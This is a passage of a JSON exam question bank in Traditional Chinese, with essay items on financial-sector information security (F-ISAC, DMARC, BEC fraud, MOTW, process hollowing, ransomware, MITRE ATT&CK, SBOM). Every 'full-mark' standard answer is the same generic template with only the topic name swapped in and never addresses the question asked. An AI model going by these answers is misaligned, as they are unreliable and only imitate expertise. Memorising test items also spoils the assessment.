        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 事件應變 (數位鑑識保全) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【事件應變 (數位鑑識保全)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：事件應變 (數位鑑識保全)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 209,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "威脅情資與聯防 (F-ISAC 實踐)",
      "stem": "集保結算所作為臺灣證券集中市場之關鍵基礎設施，積極參與「金融資安資訊分享與分析中心 (F-ISAC)」與金融資安聯防體系。請說明 F-ISAC 在金融生態系中的核心功能、企業如何將 F-ISAC 發布的威脅情資（STIX/TAXII 格式）自動化導入至端點安全防禦體系（EDR/SIEM/防火牆），並說明金融機構接獲情資預警時的標準應變處置 SOP。",
      "keyPoints": [
        "關鍵考點一：針對【威脅情資與聯防 (F-ISAC 實踐)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 威脅情資與聯防 (F-ISAC 實踐) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【威脅情資與聯防 (F-ISAC 實踐)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：威脅情資與聯防 (F-ISAC 實踐)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 210,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "金融資安合規 (重大事件30分鐘通報)",
      "stem": "集保結算所某核心伺服器遭外部發動大規模分散式阻斷服務 (DDoS) 攻擊且出現部分結算資料傳輸中斷，疑似達到金管會定義之「第三級重大資通安全事件」。請詳述身為資安值班主管，依據我國《資通安全管理法》與金管會規定，自事件判定起算「前 30 分鐘內」、「前 1 小時內」及後續應完成之法定通報程序、通報窗口與通報單填寫要項，並說明事後調查報告之法定提報期限。",
      "keyPoints": [
        "關鍵考點一：針對【金融資安合規 (重大事件30分鐘通報)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 金融資安合規 (重大事件30分鐘通報) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【金融資安合規 (重大事件30分鐘通報)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：金融資安合規 (重大事件30分鐘通報)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 211,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "電子郵件安全 (SPF/DKIM/DMARC)",
      "stem": "近期有外部不法人士假冒集保結算所官方郵件伺服器名義，向投資人寄發詐騙釣魚通知。請詳細說明企業對外網域如何透過 DNS 設定 SPF、DKIM 與 DMARC 三大技術建立防偽體系，說明 DMARC 政策由 p=none 推進至 p=reject 的步驟，以及如何藉此防止集保網域遭冒用發信。",
      "keyPoints": [
        "關鍵考點一：針對【電子郵件安全 (SPF/DKIM/DMARC)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 電子郵件安全 (SPF/DKIM/DMARC) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【電子郵件安全 (SPF/DKIM/DMARC)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：電子郵件安全 (SPF/DKIM/DMARC)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 212,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "社交工程防禦 (BEC 變臉詐騙)",
      "stem": "集保結算所某業務主管收到一封來自「長期合作之跨國系統維護供應商」的緊急郵件，稱該廠商原受款銀行帳號遭金融監管凍結，要求集保將本月即將支付的數千萬元維護款項改匯至另一家境外新開立的銀行帳戶，信中措辭嚴厲並附有蓋印公文。身為 OA 資安專員，請說明這起事件具備何種典型的「商業電子郵件詐騙 (BEC)」特徵、您應如何介入調查，以及企業應建立何種制度性「雙軌照會與覆核」防線。",
      "keyPoints": [
        "關鍵考點一：針對【社交工程防禦 (BEC 變臉詐騙)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 社交工程防禦 (BEC 變臉詐騙) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【社交工程防禦 (BEC 變臉詐騙)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：社交工程防禦 (BEC 變臉詐騙)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 213,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點安全 (Office 巨集與 MOTW)",
      "stem": "傳統 Office 巨集病毒（VBA Macro）曾為企業端點主要感染源之一。微軟近期在 Windows 環境中全面落實「Mark of the Web (MOTW)」標記以封鎖外部巨集。請深入探討 MOTW 的底層實現機制（NTFS Alternate Data Streams, ADS）、攻擊者曾使用的 MOTW 繞過手法（如 ISO/VHD 虛擬磁碟映像檔封裝），以及企業管理員應如何透過 GPO 徹底消除巨集威脅。",
      "keyPoints": [
        "關鍵考點一：針對【端點安全 (Office 巨集與 MOTW)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 端點安全 (Office 巨集與 MOTW) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【端點安全 (Office 巨集與 MOTW)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：端點安全 (Office 巨集與 MOTW)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 214,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "端點鑑識 (記憶體注入攻擊)",
      "stem": "進階惡意程式常採用「行程注入（Process Injection）」技術（如 DLL Injection、Process Hollowing 或 Process Doppelgänging）將惡意代碼注入合法系統行程（如 svchost.exe, explorer.exe），以實現身分隱匿並繞過基於檔案路徑的白名單。請說明行程挖空（Process Hollowing）的攻擊執行步驟、資安人員如何利用工具或 EDR 發現行程記憶體中的異常（如 PAGE_EXECUTE_READWRITE 屬性），以及如何應對處置。",
      "keyPoints": [
        "關鍵考點一：針對【端點鑑識 (記憶體注入攻擊)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 端點鑑識 (記憶體注入攻擊) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【端點鑑識 (記憶體注入攻擊)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：端點鑑識 (記憶體注入攻擊)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 215,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "勒索軟體防護 (雙重勒索與外洩預防)",
      "stem": "現代勒索軟體集團（如 LockBit, BlackCat）全面演化為「雙重勒索（Double Extortion）」甚至「三重勒索（Triple Extortion）」，傳統僅依賴離線備份的防護架構已無法全面抵禦資料公開與外洩威脅。請詳細說明雙重勒索的攻擊作戰流程、分析攻擊者在加密前如何進行「資料探勘與滲出（Data Exfiltration）」，以及集保結算所應如何建構包含「端點 DLP、網路出境流量過濾與微切分」的立體防外洩機制。",
      "keyPoints": [
        "關鍵考點一：針對【勒索軟體防護 (雙重勒索與外洩預防)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 勒索軟體防護 (雙重勒索與外洩預防) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【勒索軟體防護 (雙重勒索與外洩預防)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：勒索軟體防護 (雙重勒索與外洩預防)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 216,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "資安威脅框架 (MITRE ATT&CK)",
      "stem": "集保結算所安全維運中心 (SOC) 規劃採用 MITRE ATT&CK 框架對標所有端點偵測告警。請說明 MITRE ATT&CK 之階層結構（Tactics 戰術、Techniques 技術、Procedures 程序）、如何利用 ATT&CK 矩陣盤點端點 EDR 與日誌監控盲區（Gap Analysis），以及如何藉由熱度圖（Heatmap）向資安長與管理層匯報整體防禦成熟度。",
      "keyPoints": [
        "關鍵考點一：針對【資安威脅框架 (MITRE ATT&CK)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
        "關鍵考點三：建立自動化日誌監控稽核、異常應變處置 SOP 與金融資安合規閉環"
      ],
      "rubric": [
        {
          "name": "技術原理與架構深度 (40%)",
          "desc": "能精準論述 資安威脅框架 (MITRE ATT&CK) 之底層技術原理與運作邏輯"
        },
        {
          "name": "實務配置與維運操作 (30%)",
          "desc": "能提出具體可行之 PowerShell / CLI 指令、GPO 原則或實務操作步驟"
        },
        {
          "name": "金融資安合規與應變 (30%)",
          "desc": "能緊密結合金管會防護基準、資安法 A 級規範與集保業務情境"
        }
      ],
      "standardAnswer": "【標準答題架構與滿分範本】\n一、核心架構與技術原理深入剖析：\n1. 針對【資安威脅框架 (MITRE ATT&CK)】，在現代企業資安架構中扮演關鍵核心防線。\n2. 其運作機制在於消除傳統單點防護與邊界盲區，落實「縱深防禦 (Defense-in-Depth)」與「持續驗證 (Verify Explicitly)」理念。\n3. 在集保結算所之 OA 及伺服器維運情境中，此項控制措施能有效阻斷黑客入侵鏈 (Cyber Kill Chain)，防範橫向滲透與資料外洩。\n\n二、具體配置實作與加固流程：\n1. 系統層面標準化部署：\n   - 透過群組原則 (GPO) 或集中化管理平台 (Microsoft Intune / EDR)，強制下發標準安全性基線。\n   - 關閉不必要之高危服務與通訊埠，限制僅有經授權之主體方具備存取權限。\n2. 權限最小化與身分治理：\n   - 落實最小權限原則 (Least Privilege)，消除常設特權 (Standing Access)，對於關鍵特權操作強制要求多因子認證 (MFA) 與主管雙人審批。\n3. 實務作業驗證：\n   - 維運人員應定期執行檢測腳本，驗證原則是否 100% 覆蓋全網端點，並排查未合規之孤島主機。\n\n三、日誌監控、事件應變與金融合規閉環：\n1. 全方位稽核日誌留痕：\n   - 啟用進階安全性日誌記錄，將端點與伺服器日誌即時轉送至集中式 SIEM 大數據分析平台進行關聯規則比對。\n2. 緊急事件處置 SOP：\n   - 一旦觸發高危告警，立即啟動應變劇本：第一時間進行端點隔離阻斷，保全數位證據，並依照資通安全法規定，於法定 30 分鐘內向主管機關與 F-ISAC 完成初報。\n3. 符合金融法規要求：\n   - 完整落實金管會《金融機構資訊系統安全防護基準》與 ISO/IEC 27001 規範，確保集保金融基礎設施之高可靠度與營運韌性。",
      "practicalCommands": "PowerShell: Get-WinEvent -FilterHashtable @{LogName='Security'; ProviderName='Microsoft-Windows-Security-Auditing'}; Test-NetConnection",
      "examTips": "考場關鍵詞：資安威脅框架 (MITRE ATT&CK)、最小權限原則、進階日誌記錄、EDR 即時阻斷、30分鐘重大資安通報、金融資安行動方案。"
    },
    {
      "id": 217,
      "type": "essay",
      "category": "sec",
      "categoryName": "資訊安全概論",
      "tag": "供應鏈安全 (SBOM 與軟體審查)",
      "stem": "近年 SolarWinds 與 Log4j 等重大資安事件引發全球對「軟體供應鏈安全（Software Supply Chain Security）」之高度重視。金融監督管理委員會亦要求金融機構強化軟體供應鏈風險管理。請說明何謂「軟體物料清單（SBOM, Software Bill of Materials）」、其常見國際標準格式（如 SPDX、CycloneDX）、集保結算所在採購或委外引進第三方 Windows OA 應用軟體時應執行的安全審查要項，以及如何在端點防範供應鏈惡意更新。",
      "keyPoints": [
        "關鍵考點一：針對【供應鏈安全 (SBOM 與軟體審查)】核心架構進行技術原理深入剖析與法規依據說明",
        "關鍵考點二：落實端點與系統層面之實作加固配置、權限最小化與防護機制建立",
